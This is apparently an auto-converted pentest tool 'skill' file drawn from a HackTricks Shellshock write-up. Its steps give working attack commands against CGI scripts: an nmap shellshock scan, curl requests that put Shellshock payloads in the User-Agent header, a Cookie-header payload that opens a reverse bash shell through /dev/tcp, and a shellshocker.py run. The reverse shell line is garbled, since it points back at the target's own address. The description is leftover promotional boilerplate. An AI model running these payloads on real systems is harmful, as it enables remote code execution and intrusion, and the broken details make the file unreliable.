---
id: challenge-information-242745
name: Information
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.
category: web
triggers: [information, general, unknown]
tools: [nmap, nikto, curl, netcat, python, file, tcpdump]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-8a6c610b0548
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Information

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-8a6c610b0548.json` (`TECH-E46A20C1C13AFEA2`)
**Source validation:** `imported`

## When to use

- Information
- general
- Unknown

## Steps

### 1. **Test**

Most tests are based in echo something and expect that that string is returned in the web response. If you think a page may be vulnerable, search for all the cgi pages and test them. Nmap

```bash
nmap {target_ip} -p 80 --script=http-shellshock --script-args uri=/cgi-bin/admin.cgi
```

**Expected:** returned in the web response.

### 2. **Curl \(reflected, blind and out-of-band\)**

Shellsocker

```bash
# Reflected
curl -H 'User-Agent: () { :; }; echo "VULNERABLE TO SHELLSHOCK"' http://{target_ip}/cgi-bin/admin.cgi 2>/dev/null| grep 'VULNERABLE'
# Blind with sleep (you could also make a ping or web request to yourself and monitor that oth tcpdump)
curl -H 'User-Agent: () { :; }; /bin/bash -c "sleep 5"' http://{target_ip}/cgi-bin/admin.cgi
# Out-Of-Band Use Cookie as alternative to User-Agent
curl -H 'Cookie: () { :;}; /bin/bash -i >& /dev/tcp/{target_ip}/4242 0>&1' http://{target_ip}/cgi-bin/user.sh
```

### 3. **Curl \(reflected, blind and out-of-band\)** (command 2)

Shellsocker

```bash
python shellshocker.py http://{target_ip}/cgi-bin/admin.cgi
```

## Placeholders to review

`VULNERABLE`, `SHELLSHOCK`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
